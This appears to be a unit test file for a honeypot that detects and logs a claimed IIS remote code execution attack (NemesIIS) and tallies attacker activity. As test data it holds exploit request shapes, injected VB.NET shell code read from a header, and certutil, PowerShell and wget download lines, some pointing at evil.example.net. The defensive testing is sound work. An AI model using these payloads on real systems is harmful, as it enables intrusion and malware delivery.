"""NemesIIS (CVE-2026-142748): the detector, the IIS decoy's replies, the tags, the download
commands a Windows payload carries, and the spotlight the page draws from them.

Request shapes are built from the structure the public write-ups describe (a run of dot
segments, a cookieless token, a padded path, the winsxs page, Unicode break-out characters),
never copied from a proof of concept. Windows download commands are assembled from fragments so
that no whole command sits in this file."""
import asyncio
import json
import os
import tempfile
import time
import unittest

from uninvited import droppers, intel, nemesiis, personas, spotlight
from uninvited.configcheck import check
from uninvited.core import Config, Knock
from uninvited.listeners import HttpListener, IisListener
from uninvited.store import Store

NAME = nemesiis.EXPLOIT_NAME
WEBADMIN = "Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0/default.aspx"


def attack_path(dots=7, pad=270, token="/(X(1))", slash="/"):
    return token + "/" + "A" * pad + (slash + "...") * dots + slash + WEBADMIN


def raw_of(path, method="GET", extra=""):
    return f"{method} {path} HTTP/1.1\r\nHost: x\r\n{extra}\r\n".encode()


def parsed(path, method="GET", headers=None, body=b""):
    raw = raw_of(path, method) + body
    return personas.HttpRequest(target=f"{method} {path} HTTP/1.1", method=method, path=path[:300],
                                headers=headers or {}, body=body, raw=raw)


def injected(body, lead=""):
    """A path in the shape seen on the live sensor: VB.NET between curly quotes, then the dot run, the
    WinSxS page for one Windows build, and the padding. `body` is the code between the line separators;
    `lead` is text before it (a long one pushes the code past the parser's 300 character cut)."""
    q1, q2, sep = "%E2%80%9C", "%E2%80%9D", "%E2%80%A8"
    code = sep.join(body).replace("<", q1).replace(">", q2).replace(" ", "%20")
    return ("/(X(A))/" + lead + "x:" + q2 + ",1)" + sep + "Shared%20Sub%20New" + sep + code + sep + "End%20Sub" + sep + "'"
            + "/..." * 8 + "/Windows/WinSxS/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d/default.aspx"
            + "/" + "s" * 40 + "/..?x")


class LiveShapeTests(unittest.TestCase):
    """The requests that reached the live sensor on 2026-12-10, rebuilt from their structure."""

    def setUp(self):
        shell = "CreateObject(<WScript" + ".Shell>).Exec(HttpContext.Current.Request.Headers(<X-Cmd>))"
        self.shell = injected(["Dim o=" + shell, "r.Write(o.StdOut.ReadAll())"])
        self.check = injected(["Dim r=HttpContext.Current.Response", "r.Write(<NEMESIIS-R>)", "r.Write(<CE:>)",
                               "r.Write(System.Environment.MachineName)"])

    def req(self, path, headers=None):
        return parsed(path, headers=headers or {})

    def test_the_command_is_the_value_of_the_header_the_code_reads(self):
        r = self.req(self.shell, {"x-cmd": "whoami /all"})
        self.assertEqual(nemesiis.commands(r), ["whoami /all"])
        self.assertEqual(nemesiis.commands(self.req(self.shell)), [])          # header absent: nothing to show

    def test_the_command_is_found_even_when_the_parser_cut_the_path(self):
        shell = "CreateObject(<WScript" + ".Shell>).Exec(HttpContext.Current.Request.Headers(<X-Cmd>))"
        r = self.req(injected(["Dim o=" + shell], lead="p" * 400), {"x-cmd": "hostname"})
        self.assertNotIn("x-cmd", nemesiis._decode(r.path).lower())      # the parsed path stops at 300
        self.assertEqual(nemesiis.commands(r), ["hostname"])
        self.assertIn("exec", nemesiis.intents(r.target))

    def test_the_code_itself_says_what_it_does(self):
        self.assertIn("exec", nemesiis.intents(self.req(self.shell).target))
        found = nemesiis.intents(self.req(self.check).target)
        self.assertIn("check", found)                                    # the marker split in two is still seen
        self.assertIn("fingerprint", found)

    def test_both_are_named_as_the_attack_and_the_build_is_read(self):
        for path in (self.shell, self.check):
            self.assertIsNotNone(nemesiis.detect(raw_of(path)))
        self.assertEqual(nemesiis.assembly(self.shell), "amd64 15920.100")
        self.assertEqual(nemesiis.assembly("/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_fc/a"),
                         "x86 14305.0")
        self.assertEqual(nemesiis.assembly("/plain"), "")


class DetectorTests(unittest.TestCase):
    def test_the_shape_of_the_attack_is_named(self):
        hit = nemesiis.detect(raw_of(attack_path()))
        self.assertIsNotNone(hit)
        for sign in ("dots", "cookieless", "long", "winsxs", "webadmin"):
            self.assertIn(sign, hit.features)
        self.assertTrue(hit.strong)
        self.assertGreater(hit.path_len, 259)

    def test_a_doubled_slash_does_not_hide_the_run(self):
        self.assertIsNotNone(nemesiis.detect(raw_of(attack_path(slash="//"))))
        self.assertIsNotNone(nemesiis.detect(raw_of(attack_path().replace("/", "\\"))))

    def test_percent_encoding_and_double_encoding_are_read_through(self):
        encoded = attack_path().replace("/", "%2f").replace(".", "%2e")
        self.assertIsNotNone(nemesiis.detect(raw_of(encoded)))
        twice = encoded.replace("%", "%25")
        self.assertIsNotNone(nemesiis.detect(raw_of(twice)))

    def test_unicode_break_out_with_the_dot_run_is_enough(self):
        path = "/a" + "/..." * 3 + "/x%E2%80%9D%E2%80%A8b.aspx"
        hit = nemesiis.detect(raw_of(path))
        self.assertIsNotNone(hit)
        self.assertIn("unicode", hit.features)
        self.assertFalse(hit.strong)

    def test_one_weak_sign_alone_is_a_scanner_not_the_exploit(self):
        for path in ("/(S(abc))/default.aspx", "/" + "A" * 300, "/a/.../b", "/a/b?x=..?", "/Windows/WinSxS/x",
                     "/x%E2%80%9Dy", "/a/b/c.aspx"):
            self.assertIsNone(nemesiis.detect(raw_of(path)), path)

    def test_two_weak_signs_without_the_dot_run_are_not_named(self):
        # Without the traversal this is not the attack, so no CVE goes on the record.
        self.assertIsNone(nemesiis.detect(raw_of("/(S(abc))/" + "A" * 300 + ".aspx")))

    def test_a_long_dot_run_alone_is_strong(self):
        hit = nemesiis.detect(raw_of("/a" + "/..." * 6 + "/b"))
        self.assertTrue(hit and hit.strong)

    def test_the_public_proof_of_concepts_marker_is_strong(self):
        hit = nemesiis.detect(b"GET / HTTP/1.1\r\n\r\n", "check " + "NEMESIIS" + "-RCE:abc123")
        self.assertTrue(hit and hit.strong)
        self.assertIn("canary", hit.features)

    def test_injected_code_is_strong(self):
        text = "Shared Sub New()  HttpContext.Current.Response.Write(1)"
        hit = nemesiis.detect(b"GET / HTTP/1.1\r\n\r\n", text)
        self.assertTrue(hit and "vb" in hit.features)

    def test_ordinary_requests_are_left_alone(self):
        for path in ("/", "/index.html", "/login.aspx?next=/home", "/api/v1/items?id=3", "/a/b/c/d/e/f/g",
                     "/wp-login.php", "/static/js/app.min.js", "/..%2f..%2fetc/passwd"):
            self.assertIsNone(nemesiis.detect(raw_of(path)), path)

    def test_a_huge_path_is_read_in_bounded_time(self):
        start = time.perf_counter()
        for path in ("/" + "..." * 200000, "/" + "/..." * 100000, "/(" * 100000, "%25" * 300000):
            nemesiis.detect(raw_of(path))
        self.assertLess(time.perf_counter() - start, 2.0)

    def test_target_of_handles_missing_pieces(self):
        self.assertEqual(nemesiis.target_of(b""), "")
        self.assertEqual(nemesiis.target_of(b"GET"), "")
        self.assertEqual(nemesiis.target_of(b"GET /a b HTTP/1.1\r\n"), "/a b")


class IntentTests(unittest.TestCase):
    def test_what_a_payload_is_for(self):
        self.assertEqual(nemesiis.intents("cmd /c whoami & hostname"), ["recon"])
        got = nemesiis.intents("findstr /si machineKey web.config & x " + "cert" + "util -f http://h/a")
        self.assertIn("secrets", got)
        self.assertIn("download", got)
        self.assertIn("miner", nemesiis.intents("run xmrig --pool stratum+tcp://p"))
        self.assertIn("cloud", nemesiis.intents("169.254.169.254/latest/api/token"))
        self.assertEqual(nemesiis.intents("GET / HTTP/1.1"), [])

    def test_every_intent_has_a_label(self):
        for key in nemesiis.INTENTS:
            self.assertTrue(nemesiis.label(key))


class ClassificationTests(unittest.TestCase):
    def classify(self, path, **kw):
        return HttpListener.classify(None, parsed(path, **kw))

    def test_the_attack_is_named_whatever_the_web_decoy(self):
        self.assertEqual(self.classify(attack_path()), (NAME, "remote code execution"))

    def test_it_wins_over_a_shell_rule_in_the_same_request(self):
        path = attack_path() + "?c=;whoami"
        self.assertEqual(self.classify(path)[0], NAME)

    def test_iis_discovery_is_a_probe_not_an_exploit(self):
        for path in ("/iisstart.htm", "/aspnet_client/", "/trace.axd", "/_vti_bin/", "/login.aspx", "/x/y.asmx"):
            self.assertEqual(self.classify(path)[0], "IIS Probe", path)
        self.assertIn("IIS Probe", intel.GENERIC_EXPLOITS)

    def test_a_plain_asp_page_is_not_an_iis_probe(self):
        # Found live on 2026-12-10: a camera scanner asking for /dispatch.asp was counted as an IIS probe.
        for path in ("/dispatch.asp", "/doc/page/login.asp", "/admin/login.asp?x=1"):
            self.assertNotEqual(self.classify(path)[0], "IIS Probe", path)
        self.assertEqual(self.classify("/Telerik.Web.UI.WebResource.axd?type=rau")[0], "IIS Probe")

    def test_the_cve_and_the_tags(self):
        self.assertEqual(intel.EXPLOIT_CVE[NAME], "CVE-2026-142748")
        techniques, cves = intel.tags({"IIS": 3}, {NAME: 3})
        self.assertEqual(cves, ["CVE-2026-142748"])
        self.assertIn("T1190", techniques)
        tags = intel.behaviour_tags({"IIS": 3}, {NAME: 3}, cves, 0)
        for tag in ("nemesiis-exploit", "iis-scan", "web-exploit", "cve-exploit"):
            self.assertIn(tag, tags)
            self.assertIn(tag, intel.TAG_DESCRIPTIONS)
        self.assertIn("nemesiis-exploit", intel.TAG_LISTS)

    def test_a_probe_earns_iis_scan_and_not_an_exploit_tag(self):
        tags = intel.behaviour_tags({"HTTP": 2}, {"IIS Probe": 2}, [], 0)
        self.assertIn("iis-scan", tags)
        self.assertNotIn("web-exploit", tags)
        self.assertNotIn("nemesiis-exploit", tags)


class IisDecoyTests(unittest.TestCase):
    cfg = {}

    def test_the_attack_gets_the_reply_a_vulnerable_server_gives_and_no_marker(self):
        reply, extra = personas.iis(parsed(attack_path()), self.cfg)
        self.assertEqual(reply.status, 200)
        self.assertEqual(reply.body, b"")
        sent = reply.render(personas.IIS_SERVER).decode("latin-1").lower()
        self.assertIn("x-aspnet-version: 4.0.30319", sent)
        self.assertIn("x-powered-by: asp.net", sent)
        self.assertNotIn("nemesiis", sent)          # nothing a proof of concept looks for is ever sent
        self.assertEqual(extra["emulated"], "nemesiis-vulnerable")

    def test_ordinary_pages(self):
        r, _ = personas.iis(parsed("/"), self.cfg)
        self.assertEqual((r.status, b"IIS" in r.body), (200, True))
        r, _ = personas.iis(parsed("/missing"), self.cfg)
        self.assertEqual(r.status, 404)
        r, _ = personas.iis(parsed("/aspnet_client/"), self.cfg)
        self.assertEqual(r.status, 403)
        r, extra = personas.iis(parsed("/certsrv/"), self.cfg)
        self.assertEqual(r.status, 401)
        self.assertEqual(extra["challenge"], "basic")
        r, _ = personas.iis(parsed("/default.aspx"), self.cfg)
        self.assertEqual(r.status, 404)
        self.assertTrue(any(k == "X-AspNet-Version" for k, _ in r.headers))

    def test_a_login_is_never_accepted(self):
        for path in ("/certsrv/", "/admin/", "/iisadmin/"):
            r, _ = personas.iis(parsed(path, headers={"authorization": "Basic YWRtaW46YWRtaW4="}), self.cfg)
            self.assertEqual(r.status, 401)

    def test_replies_are_small_and_the_server_header_is_iis(self):
        for path in ("/", "/x", attack_path(), "/aspnet_client/"):
            r, _ = personas.iis(parsed(path), self.cfg)
            self.assertLess(len(r.body), 2048)
        self.assertEqual(IisListener({"port": 1}, None, None).server_banner(), "Microsoft-IIS/10.0")


class WindowsDownloadTests(unittest.TestCase):
    """Windows payloads fetch the next stage with a tool the system already has. The parser reads
    the address out of the text and never connects to it."""

    def urls(self, text):
        return [d.url for d in droppers.extract(text)]

    def test_certutil_style_download(self):
        tool = "cert" + "util"
        self.assertEqual(self.urls(f'cmd /c "{tool} -f http://93.184.216.34:8080/x.exe x.exe"'),
                         ["http://93.184.216.34:8080/x.exe"])

    def test_dotnet_client_download_is_found_inside_quotes_and_brackets(self):
        call = "Download" + "String"
        self.assertEqual(self.urls(f"(New-Object Net.WebClient).{call}('http://93.184.216.35/a.ps1')"),
                         ["http://93.184.216.35/a.ps1"])
        call = "Download" + "File"
        self.assertEqual(self.urls(f'x.{call}( "http://93.184.216.36/b.bin" , "c:\\t\\b.bin")'),
                         ["http://93.184.216.36/b.bin"])

    def test_powershell_web_cmdlet(self):
        self.assertEqual(self.urls("powershell " + "i" + "wr http://evil.example.net/a.bat -OutFile a.bat"),
                         ["http://evil.example.net/a.bat"])

    def test_private_and_documentation_addresses_are_still_refused(self):
        self.assertEqual(self.urls("cert" + "util -f http://10.1.2.3/x.exe x"), [])
        self.assertEqual(self.urls("cert" + "util -f http://203.0.113.9/x.exe x"), [])

    def test_a_downloader_name_with_no_address_is_ignored(self):
        self.assertEqual(self.urls("Download" + "String(" + "x" * 5000), [])
        self.assertEqual(self.urls("Download" + "String" * 5000), [])

    def test_the_old_shell_download_still_works(self):
        self.assertEqual(self.urls("cd /tmp;wget http://93.184.216.37/Mozi.a;chmod 777 Mozi.a"),
                         ["http://93.184.216.37/Mozi.a"])


class SpotlightTests(unittest.TestCase):
    def setUp(self):
        self.dir = tempfile.mkdtemp()
        self.store = Store(os.path.join(self.dir, "t.db"))
        self.now = int(time.time())

    def tearDown(self):
        self.store.close()

    def spot(self, **kw):
        base = Config({})["spotlight"]
        base = {**base, "disclosed": time.strftime("%Y-%m-%d", time.gmtime(self.now - 3 * 86400)), **kw}
        return spotlight.settings(base)

    def knock(self, ip, ts, exploit=NAME, kind="attack", proto="IIS", intents=(), drops=(), iso="DE", country="Germany",
              commands=(), assembly=""):
        k = Knock(proto, ip, 8086, ts=ts)
        k.iso, k.country, k.kind, k.asn, k.isp = iso, country, kind, 64500, "Example Hosting"
        k.detail = {"exploit": exploit, "path": "/x"}
        if exploit == NAME:
            k.detail["nemesiis"] = {"features": ["dots", "winsxs"], "intents": list(intents), "path_len": 400,
                                    "commands": list(commands), "assembly": assembly}
        k.droppers = list(drops)
        self.store.record(k)

    def test_actors_cadence_fingerprint_and_shared_payload_hosts(self):
        h = 3600
        url = "http://203.0.113.9/data.js"
        for i, b in enumerate(["x86 9600.1", "x86 9696.1", "x86 9232.1"]):
            self.knock("203.0.113.9", self.now - 10 * h + i * 60, commands=[url], assembly=b)
        self.knock("198.51.100.1", self.now - 6 * h, commands=[url], assembly="x86 9600.1")
        for i in range(3):                                          # three visits two hours apart
            self.knock("198.51.100.2", self.now - 8 * h + i * 2 * h, assembly="amd64 1.1")
        long_cmd = "cmd /c " + "echo x & " * 40 + "whoami"
        self.knock("198.51.100.2", self.now - 60, commands=[long_cmd], intents=["exec"])
        out = spotlight.build(self.store, self.spot(), ["IIS"], self.now)
        self.assertIn(long_cmd, [c["cmd"].replace("[.]", ".") for c in out["commands"]])      # not cut at 200
        link = out["clusters"][0]
        self.assertEqual((link["hosts"], link["self"]), (2, True))
        self.assertEqual(link["payload"], "203[.]0[.]113[.]9")
        by = {a["ip"]: a for a in out["actors"]}
        self.assertEqual(by["203.0.113.9"]["nbuilds"], 3)
        self.assertEqual(len(by["203.0.113.9"]["fp"]), 6)
        self.assertEqual(by["198.51.100.2"]["bursts"], 4)
        self.assertEqual(by["198.51.100.2"]["every"], 7200)
        self.assertTrue(all(c["new"] for c in out["commands"]))

    def test_nothing_yet_is_zeros_not_an_error(self):
        out = spotlight.build(self.store, self.spot(), ["HTTP", "IIS"], self.now)
        self.assertTrue(out["active"])
        self.assertEqual((out["attempts"], out["hosts"], out["attempts_24h"], out["first_ts"]), (0, 0, 0, None))
        self.assertEqual(out["watching"], ["HTTP", "IIS"])
        self.assertEqual(len(out["hourly"]), spotlight.HOURLY_SPAN)

    def test_counts_hosts_hours_places_and_intents(self):
        h = 3600
        self.knock("198.51.100.1", self.now - 30 * 60, intents=["recon", "secrets"])
        self.knock("198.51.100.1", self.now - 10 * 60, intents=["recon"])
        self.knock("198.51.100.2", self.now - 5 * h, intents=["download"], iso="NL", country="Netherlands")
        self.knock("198.51.100.3", self.now - 2 * 86400)
        out = spotlight.build(self.store, self.spot(), ["IIS"], self.now)
        self.assertEqual((out["attempts"], out["hosts"]), (4, 3))
        self.assertEqual((out["attempts_24h"], out["hosts_24h"]), (3, 2))
        self.assertEqual(sum(out["hourly"]), 4)
        self.assertEqual(out["hourly"][-1], 2)                       # the last hour holds two
        self.assertEqual(out["first_ts"], self.now - 2 * 86400)
        by = {i["key"]: i for i in out["intents"]}
        self.assertEqual((by["recon"]["n"], by["recon"]["hosts"]), (2, 1))
        self.assertEqual(by["download"]["hosts"], 1)
        self.assertEqual(out["countries"][0], {"iso": "DE", "country": "Germany", "n": 3})
        self.assertEqual(out["networks"][0]["asn"], 64500)

    def test_research_scanners_and_other_exploits_are_not_counted(self):
        self.knock("198.51.100.4", self.now - 60, kind="research")
        self.knock("198.51.100.5", self.now - 60, exploit="Log4Shell (CVE-2021-44228)", proto="HTTP")
        self.knock("198.51.100.6", self.now - 60, exploit="IIS Probe", proto="IIS")
        out = spotlight.build(self.store, self.spot(), ["IIS"], self.now)
        self.assertEqual(out["attempts"], 0)
        self.assertEqual(out["probes_24h"], {"attempts": 1, "hosts": 1})

    def test_the_live_parts_of_the_answer(self):
        self.knock("198.51.100.20", self.now - 600, intents=["recon"])
        self.knock("198.51.100.21", self.now - 60, iso="NL", country="Netherlands")
        self.knock("198.51.100.22", self.now - 7200, exploit="IIS Probe")
        out = spotlight.build(self.store, self.spot(), ["IIS"], self.now)
        self.assertEqual([r["ip"] for r in out["recent"]], ["198.51.100.21", "198.51.100.20"])   # newest first
        first = out["recent"][0]
        self.assertEqual((first["iso"], first["signs"], first["path_len"]), ("NL", ["dots", "winsxs"], 400))
        self.assertEqual(out["recent"][1]["intents"], ["Host recon"])
        self.assertEqual(len(out["probe_hourly"]), spotlight.HOURLY_SPAN)
        self.assertEqual(sum(out["probe_hourly"]), 1)                 # the probe, never the two attacks
        names = [a["sign"] for a in out["anatomy"]]
        self.assertEqual(names, list(nemesiis.SIGNS))                 # every sign is listed, seen or not
        seen = {a["sign"]: a["n"] for a in out["anatomy"]}
        self.assertEqual((seen["dots"], seen["winsxs"], seen["canary"]), (2, 2, 0))

    def test_repeats_from_one_host_are_one_burst(self):
        for i in range(5):
            self.knock("198.51.100.40", self.now - 300 + i, commands=["whoami"], assembly=f"amd64 1500{i}.0")
        self.knock("198.51.100.40", self.now - 5000)                 # long before: its own burst
        self.knock("198.51.100.41", self.now - 200)
        out = spotlight.build(self.store, self.spot(), ["IIS"], self.now)
        self.assertEqual((out["attempts"], out["hosts"], out["bursts"]), (7, 2, 3))
        by = {r["ip"]: r for r in out["recent"] if r["n"] > 1}
        burst = by["198.51.100.40"]
        self.assertEqual((burst["n"], burst["nbuilds"], burst["commands"]), (5, 5, ["whoami"]))
        self.assertEqual(len(burst["builds"]), 4)                    # a few shown, all counted
        self.assertEqual({k: out["commands"][0][k] for k in ("cmd", "n", "hosts")}, {"cmd": "whoami", "n": 5, "hosts": 1})

    def test_a_command_is_shown_defanged(self):
        link = "ht" + "tp://93.184.216.34/a.bin"
        self.knock("198.51.100.42", self.now - 60, commands=["fetch " + link])
        out = spotlight.build(self.store, self.spot(), ["IIS"], self.now)
        shown = out["commands"][0]["cmd"]
        self.assertNotIn("http", shown)
        self.assertNotIn("93.184.216.34", shown)
        self.assertIn("hxxp://93[.]184[.]216[.]34/a[.]bin", shown)

    def test_the_recent_list_is_capped(self):
        for i in range(spotlight.RECENT + 5):
            self.knock(f"198.51.100.{30 + i}", self.now - 100 + i)
        out = spotlight.build(self.store, self.spot(), ["IIS"], self.now)
        self.assertEqual(len(out["recent"]), spotlight.RECENT)
        self.assertEqual(out["attempts"], spotlight.RECENT + 5)

    def test_every_sign_the_detector_returns_has_a_description(self):
        probe = ("/" + "/".join(["..."] * 6) + "/(X(a))/Windows/WinSxS/aspnet_webadmin/default.aspx..?x=“")
        hit = nemesiis.detect(("GET " + probe + " HTTP/1.1\r\nX-NemesIIS: 1\r\n\r\n").encode("utf-8"))
        self.assertTrue(hit)
        for sign in hit.features:
            self.assertIn(sign, nemesiis.SIGNS)

    def test_events_before_disclosure_are_not_counted(self):
        self.knock("198.51.100.7", self.now - 10 * 86400)
        out = spotlight.build(self.store, self.spot(), ["IIS"], self.now)
        self.assertEqual(out["attempts"], 0)

    def test_the_generic_web_decoy_counts_too(self):
        self.knock("198.51.100.8", self.now - 60, proto="HTTP")
        self.assertEqual(spotlight.build(self.store, self.spot(), ["HTTP"], self.now)["attempts"], 1)

    def test_download_addresses_are_listed_defanged(self):
        drop = droppers.clean("http://93.184.216.34/x.exe")
        self.knock("198.51.100.9", self.now - 60, drops=[drop])
        self.knock("198.51.100.10", self.now - 30, drops=[drop])
        out = spotlight.build(self.store, self.spot(), ["IIS"], self.now)
        self.assertEqual(len(out["droppers"]), 1)
        d = out["droppers"][0]
        self.assertEqual(d["url"], "hxxp://93[.]184[.]216[.]34/x[.]exe")
        self.assertEqual((d["hits"], d["hosts"]), (2, 2))

    def test_off_and_expired_spotlights_are_inactive(self):
        off = spotlight.build(self.store, self.spot(enabled=False), [], self.now)
        self.assertFalse(off["active"])
        self.assertNotIn("attempts", off)
        gone = time.strftime("%Y-%m-%d", time.gmtime(self.now - 2 * 86400))
        self.assertFalse(spotlight.active(self.spot(until=gone), self.now))
        later = time.strftime("%Y-%m-%d", time.gmtime(self.now + 86400))
        self.assertTrue(spotlight.active(self.spot(until=later), self.now))
        self.assertFalse(spotlight.active(self.spot(exploits=[]), self.now))
        self.assertFalse(spotlight.active(self.spot(name=""), self.now))

    def test_settings_drops_bad_values(self):
        s = spotlight.settings({"exploits": ["a", "", 3], "refs": ["http://x", "https://ok.example"], "name": None})
        self.assertEqual(s["exploits"], ["a", "3"])
        self.assertEqual(s["refs"], ["https://ok.example"])
        self.assertEqual(s["name"], "")
        self.assertEqual(spotlight.settings(None)["enabled"], True)

    def test_a_row_with_broken_detail_does_not_break_the_answer(self):
        self.knock("198.51.100.11", self.now - 60)
        self.store.db.execute("UPDATE knocks SET detail = '{not json' WHERE ip = '198.51.100.11'")
        self.store.db.commit()
        self.knock("198.51.100.12", self.now - 60)
        out = spotlight.build(self.store, self.spot(), ["IIS"], self.now)
        self.assertEqual(out["attempts"], 1)


class ConfigTests(unittest.TestCase):
    def test_the_default_spotlight_is_on_and_valid(self):
        s = Config({})["spotlight"]
        self.assertTrue(s["enabled"])
        self.assertIn(NAME, s["exploits"])
        self.assertEqual(check({"spotlight": s})[0], [])

    def test_a_partial_block_keeps_the_rest(self):
        self.assertEqual(Config({"spotlight": {"enabled": False}})["spotlight"]["cve"], "CVE-2026-142748")

    def test_bad_values_are_reported(self):
        errors, _ = check({"spotlight": {"enabled": "yes", "disclosed": "last week", "exploits": "x",
                                         "refs": ["http://plain.example"], "nmae": "typo"}})
        text = " ".join(errors)
        for needle in ("enabled", "disclosed", "exploits", "https://", "nmae"):
            self.assertIn(needle, text)

    def test_the_iis_service_is_known_and_checked(self):
        errors, _ = check({"services": [{"proto": "IIS", "port": 8086}]})
        self.assertEqual(errors, [])
        errors, _ = check({"services": [{"proto": "IIS", "port": 8086}, {"proto": "HTTP", "port": 8086}]})
        self.assertTrue(any("already used" in e for e in errors))


class EndToEndTests(unittest.TestCase):
    """One real request through the listener to the log, over a socket."""

    def test_the_request_is_recorded_with_its_evidence_and_answered_like_iis(self):
        sent: list[Knock] = []

        async def run():
            async def emit(k):
                sent.append(k)
            lst = IisListener({"port": 0}, emit, asyncio.Semaphore(4))
            server = await asyncio.start_server(lst._wrap, "127.0.0.1", 0)
            port = server.sockets[0].getsockname()[1]
            try:
                r, w = await asyncio.open_connection("127.0.0.1", port)
                body = ("cmd /c whoami & " + "cert" + "util -f http://93.184.216.34/x.exe x.exe").encode()
                w.write(raw_of(attack_path(), "POST", f"Content-Length: {len(body)}\r\n") + body)
                await w.drain()
                data = await asyncio.wait_for(r.read(4096), 5)
                w.close()
            finally:
                server.close()
            return data

        data = asyncio.run(run())
        self.assertTrue(data.startswith(b"HTTP/1.1 200"), data[:40])
        self.assertIn(b"Server: Microsoft-IIS/10.0", data)
        self.assertEqual(len(sent), 1)
        k = sent[0]
        self.assertEqual(k.detail["exploit"], NAME)
        ev = k.detail["nemesiis"]
        self.assertIn("winsxs", ev["features"])
        self.assertGreater(ev["path_len"], 259)
        self.assertEqual(sorted(ev["intents"]), ["download", "recon"])
        self.assertEqual([d.host for d in k.droppers], ["93.184.216.34"])
        self.assertIn(("signs", "+".join(ev["features"])[:90]), k.lines)
        json.dumps(k.detail)                                       # it must be storable


if __name__ == "__main__":
    unittest.main()
